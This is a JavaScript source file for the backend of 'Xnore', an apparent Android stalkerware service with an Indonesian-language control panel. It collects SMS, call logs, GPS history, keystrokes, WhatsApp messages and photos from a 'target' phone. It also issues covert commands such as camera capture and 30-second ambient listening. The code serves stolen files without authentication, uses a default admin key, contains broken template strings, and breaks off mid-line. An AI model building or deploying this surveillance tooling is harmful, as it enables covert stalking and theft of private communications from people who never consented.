const express = require('express');
const { Pool } = require('pg');
const multer = require('multer');
const crypto = require('crypto');

const app = express();
const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: { rejectUnauthorized: false }
});
const ADMIN = process.env.ADMIN_KEY || 'ganti-kunci-ini';
const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 15 * 1024 * 1024 }
});

app.use(express.json({ limit: '2mb' }));
const q = (t, p) => pool.query(t, p);

async function devAuth(req, res, next) {
  try {
    const dev = req.header('X-Device-Id') || '';
    const tok = (req.header('Authorization') || '').replace('Bearer ', '');
    const r = await q('SELECT id FROM devices WHERE device_id=$1 AND token=$2', [dev, tok]);
    if (!r.rowCount) return res.status(401).json({ ok: false });
    req.dev = r.rows[0].id;
    await q('UPDATE devices SET last_seen=now() WHERE id=$1', [req.dev]);
    next();
  } catch (e) { res.status(500).json({ ok: false }); }
}

/* ---------- API perangkat ---------- */

app.post('/v1/register', async (req, res) => {
  const { email, device_id, model, brand } = req.body;
  if (!device_id) return res.status(400).json({ ok: false });
  const token = crypto.randomBytes(24).toString('hex');
  await q(`INSERT INTO devices (device_id, token, email, model, brand)
           VALUES ($1,$2,$3,$4,$5)
           ON CONFLICT (device_id) DO UPDATE
           SET token=EXCLUDED.token, email=EXCLUDED.email, model=EXCLUDED.model`,
          [device_id, token, email, model, brand]);
  res.json({ ok: true, token });
});

app.post('/v1/ingest/sms', devAuth, async (req, res) => {
  const { address, body, dir, ts } = req.body;
  await q('INSERT INTO sms (device,address,body,dir,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, address, body, dir, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/call', devAuth, async (req, res) => {
  const { number, type, duration, ts } = req.body;
  await q('INSERT INTO calls (device,number,type,duration,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, number, type, duration, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/location', devAuth, async (req, res) => {
  const { lat, lng, acc, ts } = req.body;
  await q('INSERT INTO locations (device,lat,lng,acc,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, lat, lng, acc, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/keylog', devAuth, async (req, res) => {
  const { app: a, pkg, text, ts } = req.body;
  await q('INSERT INTO keylogs (device,app,pkg,text,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, a, pkg, text, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/chat', devAuth, async (req, res) => {
  const { app: a, from, text, ts } = req.body;
  await q('INSERT INTO chats (device,app,sender,text,ts) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, a, from, text, ts]);
  res.json({ ok: true });
});

app.post('/v1/ingest/heartbeat', devAuth, async (req, res) => {
  const { battery, charging } = req.body;
  await q('UPDATE devices SET battery=$2, charging=$3, last_seen=now() WHERE id=$1',
    [req.dev, battery, charging]);
  res.json({ ok: true });
});

app.post('/v1/ingest/file', devAuth, upload.single('file'), async (req, res) => {
  if (!req.file) return res.status(400).json({ ok: false });
  await q('INSERT INTO files (device,kind,name,mime,data) VALUES ($1,$2,$3,$4,$5)',
    [req.dev, req.body.kind || 'file', req.file.originalname, req.file.mimetype, req.file.buffer]);
  res.json({ ok: true });
});

app.post('/v1/ingest/camera_status', devAuth, (req, res) => res.json({ ok: true }));
app.post('/v1/commands/ack', devAuth, (req, res) => res.json({ ok: true }));

app.get('/v1/commands', devAuth, async (req, res) => {
  const r = await q('SELECT id, code FROM commands WHERE device=$1 AND sent_at IS NULL ORDER BY id LIMIT 10', [req.dev]);
  for (const row of r.rows) await q('UPDATE commands SET sent_at=now() WHERE id=$1', [row.id]);
  res.json({ commands: r.rows.map(x => ({ code: x.code })) });
});

app.get('/files/:id', async (req, res) => {
  const r = await q('SELECT mime, data FROM files WHERE id=$1', [req.params.id]);
  if (!r.rowCount) return res.status(404).end();
  res.set('Content-Type', r.rows[0].mime || 'application/octet-stream');
  res.set('Cache-Control', 'public, max-age=86400');
  res.send(r.rows[0].data);
});

/* ---------- Panel ---------- */

const esc = s => String(s ?? '').replace(/[<>&"]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;', '"': '&quot;' }[c]));
const when = t => t ? new Date(Number(t)).toLocaleString('id-ID', { hour: '2-digit', minute: '2-digit', day: '2-digit', month: '2-digit' }) : '-';
const ago = t => {
  const m = Math.round((Date.now() - new Date(t).getTime()) / 60000);
  if (m < 1) return 'baru saja';
  if (m < 60) return m + ' mnt lalu';
  if (m < 1440) return Math.round(m / 60) + ' jam lalu';
  return Math.round(m / 1440) + ' hari lalu';
};

const CSS = `
*{box-sizing:border-box}
body{margin:0;font:13px/1.5 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;background:#eef1f6;color:#111827}
.wrap{display:flex;min-height:100vh;max-width:940px;margin:0 auto;background:#fff}
aside{width:180px;flex:0 0 180px;background:#16233a;padding:12px 0}
.brand{display:flex;align-items:center;gap:8px;padding:0 14px 14px;color:#fff;font-weight:600;font-size:16px;letter-spacing:.3px}
.mark{width:24px;height:24px;border-radius:6px;background:#2b7cff;display:grid;place-items:center;font-size:13px;font-weight:700}
.nav{display:block}
.nav b{display:block;padding:9px 14px 4px;font-size:9px;letter-spacing:.9px;color:#5d718e;text-transform:uppercase}
.nav a{display:flex;align-items:center;gap:8px;padding:7px 14px;color:#9fb0c8;text-decoration:none;font-size:12px;border-left:2px solid transparent}
.nav a:hover{background:#ffffff10;color:#fff}
.nav a.on{background:#2b7cff26;border-left-color:#2b7cff;color:#fff}
main{flex:1;min-width:0}
.top{display:flex;flex-wrap:wrap;gap:6px;align-items:center;padding:9px 12px;border-bottom:1px solid #e3e7ee;background:#f5f7fa}
select{font:inherit;font-size:11.5px;padding:5px 7px;border:1px solid #e3e7ee;border-radius:6px;background:#fff;max-width:200px}
.pill{font-size:10px;padding:3px 8px;border-radius:20px;border:1px solid #e3e7ee;color:#6b7280;display:inline-flex;gap:4px;align-items:center}
.pill.live{color:#0e8f6e;border-color:#0e8f6e55;background:#0e8f6e12}
.pill.warn{color:#b45309;border-color:#b4530955;background:#b4530912}
.trial{display:flex;align-items:center;gap:8px;padding:7px 12px;background:#fff7e6;border-bottom:1px solid #ffe0a3;font-size:10.5px;color:#8a5a00}
.trial b{margin-left:auto;border:1px solid #d9a13a;border-radius:5px;padding:2px 8px;font-weight:400;background:#fff}
.view{padding:14px}
h1{font-size:16px;margin:0 0 3px;font-weight:600}
.sub{font-size:11.5px;color:#6b7280;margin-bottom:14px}
h2{font-size:10px;letter-spacing:.8px;text-transform:uppercase;color:#6b7280;margin:18px 0 7px;font-weight:600}
.cards{display:grid;grid-template-columns:repeat(3,1fr);gap:8px}
.card{border:1px solid #e3e7ee;border-radius:9px;padding:10px;background:#f5f7fa}
.card span{display:block;font-size:10px;color:#6b7280;margin-bottom:2px}
.card b{font-size:19px;font-weight:600}
table{width:100%;border-collapse:collapse;font-size:12px}
td,th{padding:8px 4px;border-bottom:1px solid #eef1f6;vertical-align:top;text-align:left}
th{font-size:9px;letter-spacing:.6px;text-transform:uppercase;color:#6b7280;border-bottom:1px solid #e3e7ee}
.m{color:#6b7280;font-size:10.5px}
.mono{font-family:ui-monospace,Menlo,monospace;font-size:11px}
.tag{font-size:9.5px;padding:1px 6px;border-radius:4px;border:1px solid #e3e7ee;color:#6b7280;white-space:nowrap}
.tag.in{color:#0e8f6e;border-color:#0e8f6e44;background:#0e8f6e10}
.tag.out{color:#2b7cff;border-color:#2b7cff44;background:#2b7cff10}
.tag.miss{color:#dc2626;border-color:#dc262644;background:#dc262610}
.feed{display:flex;flex-direction:column}
.fi{display:flex;gap:9px;padding:9px 0;border-bottom:1px solid #eef1f6;font-size:12px}
.fi i{font-style:normal;width:16px;color:#2b7cff}
.fi span{display:block;font-size:10.5px;color:#6b7280}
.grid{display:grid;grid-template-columns:repeat(4,1fr);gap:7px}
.grid a{aspect-ratio:1;border-radius:8px;overflow:hidden;border:1px solid #e3e7ee;display:block}
.grid img{width:100%;height:100%;object-fit:cover}
.cmds{display:grid;grid-template-columns:1fr 1fr;gap:7px}
.btn{display:block;text-align:center;font:inherit;font-size:11.5px;padding:9px;border-radius:7px;border:1px solid #2b7cff;background:#2b7cff12;color:#1d5fd6;text-decoration:none}
.btn:hover{background:#2b7cff22}
.klog{background:#0d1117;border-radius:8px;padding:10px;font-family:ui-monospace,monospace;font-size:11px;color:#8ee6a8;line-height:1.8}
.klog b{color:#5aa9ff;font-weight:400}
.klog em{color:#6b7d8f;font-style:normal}
.row{display:flex;justify-content:space-between;gap:10px;padding:9px 0;border-bottom:1px solid #eef1f6;font-size:12px}
.empty{padding:22px;text-align:center;color:#6b7280;border:1px dashed #e3e7ee;border-radius:9px;font-size:12px}
@media(max-width:560px){
 .wrap{flex-direction:column}
 aside{width:auto;flex:none;padding:8px 0 0}
 .brand{padding:0 12px 8px;font-size:15px}
 .nav{display:flex;overflow-x:auto;gap:1px;padding:0 6px 6px;-webkit-overflow-scrolling:touch}
 .nav b{display:none}
 .nav a{border-left:0;border-bottom:2px solid transparent;white-space:nowrap;padding:7px 9px;font-size:11.5px}
 .nav a.on{border-bottom-color:#2b7cff;background:#2b7cff12}
 .cards{grid-template-columns:repeat(3,1fr)}
 .grid{grid-template-columns:repeat(3,1fr)}
}
`;

const NAV = [
  ['Monitor', [['dash', '▦', 'Dashboard'], ['sms', '✉', 'SMS'], ['calls', '☎', 'Log panggilan'], ['wa', '◉', 'WhatsApp'], ['key', '⌨', 'Keylogger']]],
  ['Lokasi', [['gps', '◈', 'GPS live']]],
  ['Media', [['photos', '▣', 'Galeri foto']]],
  ['Alat', [['cmd', '⌘', 'Perintah jauh'], ['set', '⚙', 'Pengaturan']]]
];

function shell(key, dev, devs, view, body) {
  const online = Date.now() - new Date(dev.last_seen).getTime() < 300000;
  const nav = NAV.map(([grup, items]) =>
    `<b>${grup}</b>` + items.map(([v, ic, lb]) =>
      `<a href="/panel?key=${key}&d=${dev.id}&v=${v}" class="${view === v ? 'on' : ''}"><span>${ic}</span>${lb}</a>`
    ).join('')).join('');

  return `<!doctype html><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1">
<title>Xnore · control panel</title><style>${CSS}</style>
<div class="wrap">
<aside>
  <div class="brand"><span class="mark">X</span> Xnore</div>
  <div class="nav">${nav}</div>
</aside>
<main>
  <div class="top">
    <select onchange="location='/panel?key=${key}&d='+this.value+'&v=${view}'">
      ${devs.map(d => `<option value="${d.id}" ${d.id === dev.id ? 'selected' : ''}>${esc(d.model || 'perangkat')} — ${esc((d.device_id || '').slice(0, 6))}</option>`).join('')}
    </select>
    <span class="pill ${online ? 'live' : 'warn'}">${online ? '● online' : '● offline'}</span>
    <span class="pill">▮ ${dev.battery ?? '?'}%</span>
    <span class="pill">${esc(ago(dev.last_seen))}</span>
  </div>
  <div class="trial">Trial · server aktif <b>upgrade</b></div>
  <div class="view">${body}</div>
</main>
</div>`;
}

async function viewBody(view, dev, key) {
  const H = (t, s) => `<h1>${t}</h1><div class="sub">${s}</div>`;
  const none = t => `<div class="empty">${t}</div>`;

  if (view === 'dash') {
    const [s, c, f, k] = await Promise.all([
      q('SELECT count(*) n FROM sms WHERE device=$1', [dev.id]),
      q('SELECT count(*) n FROM calls WHERE device=$1', [dev.id]),
      q('SELECT count(*) n FROM files WHERE device=$1', [dev.id]),
      q('SELECT count(*) n FROM keylogs WHERE device=$1', [dev.id])
    ]);
    const act = await Promise.all([
      q('SELECT address, body, ts FROM sms WHERE device=$1 ORDER BY id DESC LIMIT 3', [dev.id]),
      q('SELECT number, duration, ts FROM calls WHERE device=$1 ORDER BY id DESC LIMIT 2', [dev.id]),
      q('SELECT lat, lng, ts FROM locations WHERE device=$1 ORDER BY id DESC LIMIT 1', [dev.id])
    ]);
    const feed = [
      ...act[0].rows.map(r => `<div class="fi"><i>✉</i><div>${esc(r.address)}<span>${when(r.ts)} · ${esc(r.body || '')}</span></div></div>`),
      ...act[1].rows.map(r => `<div class="fi"><i>☎</i><div>${esc(r.number)}<span>${when(r.ts)} · ${r.duration}s</span></div></div>`)
    ].join('') || none('Belum ada aktivitas');

    const loc = act[2].rows[0];
    return H('Ringkasan perangkat', `${esc(dev.model || '-')} · Android · terdaftar ${when(dev.created_at)}`)
      + `<div class="cards">
          <div class="card"><span>SMS</span><b>${s.rows[0].n}</b></div>
          <div class="card"><span>Panggilan</span><b>${c.rows[0].n}</b></div>
          <div class="card"><span>Foto</span><b>${f.rows[0].n}</b></div></div>`
      + `<h2>Aktivitas terbaru</h2><div class="feed">${feed}</div>`
      + `<h2>Posisi terakhir</h2>`
      + (loc ? `<div class="row"><div class="mono">${loc.lat.toFixed(5)}, ${loc.lng.toFixed(5)}</div><div class="m">${when(loc.ts)}</div></div>
                <div class="cmds" style="margin-top:8px"><a class="btn" href="https://maps.google.com/?q=${loc.lat},${loc.lng}" target=_blank>Buka peta</a>
                <a class="btn" href="/panel?key=${key}&d=${dev.id}&v=gps">Semua lokasi</a></div>` : none('Belum ada data lokasi'));
  }

  if (view === 'sms') {
    const r = await q('SELECT * FROM sms WHERE device=$1 ORDER BY id DESC LIMIT 80', [dev.id]);
    if (!r.rowCount) return H('SMS', 'Pesan masuk dan keluar') + none('Belum ada SMS');
    return H('SMS', `${r.rowCount} pesan terakhir`) + `<table>${r.rows.map(s =>
      `<tr><td class="m" style="width:90px">${esc(s.address)}<br>${when(s.ts)}</td><td>${esc(s.body)}</td></tr>`).join('')}</table>`;
  }

  if (view === 'calls') {
    const r = await q('SELECT * FROM calls WHERE device=$1 ORDER BY id DESC LIMIT 80', [dev.id]);
    if (!r.rowCount) return H('Log panggilan', 'Durasi dan waktu panggilan') + none('Belum ada panggilan');
    const t = n => n === 1 ? ['in', 'masuk'] : n === 2 ? ['out', 'keluar'] : ['miss', 'tak terjawab'];
    return H('Log panggilan', `${r.rowCount} panggilan terakhir`) + `<table>${r.rows.map(c =>
      `<tr><td style="width:80px"><span class="tag ${t(c.type)[0]}">${t(c.type)[1]}</span></td>
       <td class="mono">${esc(c.number)}</td><td class="m">${c.duration}s</td><td class="m">${when(c.ts)}</td></tr>`).join('')}</table>`;
  }

  if (view === 'wa') {
    const r = await q('SELECT * FROM chats WHERE device=$1 ORDER BY id DESC LIMIT 100', [dev.id]);
    if (!r.rowCount) return H('WhatsApp', 'Chat dari notifikasi') + none('Belum ada chat tertangkap');
    return H('WhatsApp', `${r.rowCount} pesan`) + `<table>${r.rows.map(c =>
      `<tr><td class="m" style="width:90px">${esc(c.sender)}<br>${when(c.ts)}</td><td>${esc(c.text)}</td></tr>`).join('')}</table>`;
  }

  if (view === 'key') {
    const r = await q('SELECT * FROM keylogs WHERE device=$1 ORDER BY id DESC LIMIT 120', [dev.id]);
    if (!r.rowCount) return H('Keylogger', 'Setiap ketukan keyboard') + none('Belum ada ketikan');
    return H('Keylogger', 'Streaming langsung') + `<div class="klog">${r.rows.map(k =>
      `<div><em>${when(k.ts)}</em> <b>[${esc(k.app)}]</b> ${esc(k.text)}</div>`).join('')}</div>`;
  }

  if (view === 'gps') {
    const r = await q('SELECT * FROM locations WHERE device=$1 ORDER BY id DESC LIMIT 100', [dev.id]);
    if (!r.rowCount) return H('GPS live', 'Riwayat koordinat') + none('Belum ada koordinat');
    const l = r.rows[0];
    return H('GPS live', 'Riwayat posisi perangkat')
      + `<div class="cards"><div class="card"><span>Latitude</span><b style="font-size:13px">${l.lat.toFixed(5)}</b></div>
         <div class="card"><span>Longitude</span><b style="font-size:13px">${l.lng.toFixed(5)}</b></div>
         <div class="card"><span>Akurasi</span><b style="font-size:13px">${Math.round(l.acc || 0)} m</b></div></div>
      + `<div class="cmds" style="margin-top:10px"><a class="btn" href="https://maps.google.com/?q=${l.lat},${l.lng}" target=_blank>Buka peta</a>
         <a class="btn" href="/panel/cmd?key=${key}&device=${dev.id}&code=LOCATE&v=gps">Minta posisi baru</a></div>`
      + `<h2>Riwayat</h2><table>${r.rows.map(x =>
        `<tr><td class="m" style="width:90px">${when(x.ts)}</td>
         <td><a class="mono" href="https://maps.google.com/?q=${x.lat},${x.lng}" target=_blank>${x.lat.toFixed(5)}, ${x.lng.toFixed(5)}</a></td></tr>`).join('')}</table>`;
  }

  if (view === 'photos') {
    const r = await q('SELECT id, kind FROM files WHERE device=$1 ORDER BY id DESC LIMIT 60', [dev.id]);
    if (!r.rowCount) return H('Galeri foto & screenshot', 'Foto kamera dan tangkapan layar') + none('Belum ada berkas');
    return H('Galeri foto & screenshot', `${r.rowCount} berkas`)
      + `<div class="grid">${r.rows.map(f => `<a href="/files/${f.id}" target=_blank><img src="/files/${f.id}" loading=lazy></a>`).join('')}</div>`;
  }

  if (view === 'cmd') {
    const cmds = [['SCREENSHOT', 'Screenshot layar'], ['CAMERA_FRONT', 'Foto kamera depan'], ['CAMERA_BACK', 'Foto kamera belakang'],
      ['AMBIENT_30', 'Dengar 30 detik'], ['LOCATE', 'Ambil lokasi'], ['LOCK', 'Kunci layar']];
    const log = await q('SELECT * FROM commands WHERE device=$1 ORDER BY id DESC LIMIT 12', [dev.id]);
    return H('Perintah jauh', 'Dikirim ke perangkat pada siklus sinkron berikutnya')
      + `<div class="cmds">${cmds.map(([c, l]) =>
        `<a class="btn" href="/panel/cmd?key=${key}&device=${dev.id}&code=${c}&v=cmd">${l}</a>`).join('')}</div>`
      + `<h2>Riwayat perintah</h2>` + (log.rowCount ? `<table>${log.rows.map(c =>
        `<tr><td class="mono">${esc(c.code)}</td><td class="m">${c.sent_at ? 'terkirim ' + when(c.sent_at) : 'menunggu'}</td></tr>`).join('')}</table>` : none('Belum ada perintah'));
  }

  return H('Pengaturan perangkat', 'Info perangkat terdaftar')
    + `<div class="row"><div>Nama perangkat</div><div class="m">${esc(dev.model || '-')}</div></div>
       <div class="row"><div>ID</div><div class="mono">${esc(dev.device_id)}</div></div>
       <div class="row"><div>Baterai</div><div class="m">${dev.battery ?? '?'}%${dev.charging ? ' · mengisi' : ''}</div></div>
       <div class="row"><div>Terakhir terlihat</div><div class="m">${ago(dev.last_seen)}</div></div>
       <div class="row"><div>Terdaftar</div><div class="m">${when(dev.created_at)}</div></div>
       <h2>Semua perangkat</h2><table>${devs => ''}` +
      `<table>${(await q('SELECT * FROM devices ORDER BY last_seen DESC')).rows.map(d =>
        `<tr><td>${esc(d.model || '-')}</td><td class="mono">${esc((d.device_id || '').slice(0, 8))}</td><td class="m">${ago(d.last_seen)}</td></tr>`).join('')}</table>`;
}

app.get('/', (req, res) => res.redirect('/panel?key=' + (req.query.key || '')));

app.get('/panel', async (req, res) => {
  const key = req.query.key || '';
  if (key !== ADMIN) return res.status(401).send(
    `<meta name=viewport content="width=device-width"><div style="font:14px system-ui;padding:24px">Kunci salah atau kosong. Buka dengan <code>?key=KUNCI</code></div>`);

  const devs = (await q('SELECT * FROM devices ORDER BY last_seen DESC LIMIT 30')).rows;
  if (!devs.length) return res.send(`<!doctype html><meta name=viewport content="width=device-width"><style>${CSS}</style>
    <div class="view" style="max-width:420px;margin:40px auto"><h1>Xnore</h1>
    <div class="sub">Server siap. Belum ada perangkat yang mendaftar.</div>
    <div class="empty">Pasang APK di HP target, lalu buka dan tekan Aktifkan.</div></div>`);

  const dev = devs.find(d => String(d.id) === String(req.query.d)) || devs[0];
  const view = req.query.v || 'dash';
  const body = await viewBody(view, dev, key);
  res.send(shell(key, dev, devs, view, body));
});

app.get('/panel/cmd', async (req, res) => {
  if (req.query.key !== ADMIN) return res.status(401).end();
  await q('INSERT INTO commands (device,code) VALUES ($1,$2)', [req.query.device, req.query.code]);
  res.redirect(`/panel?key
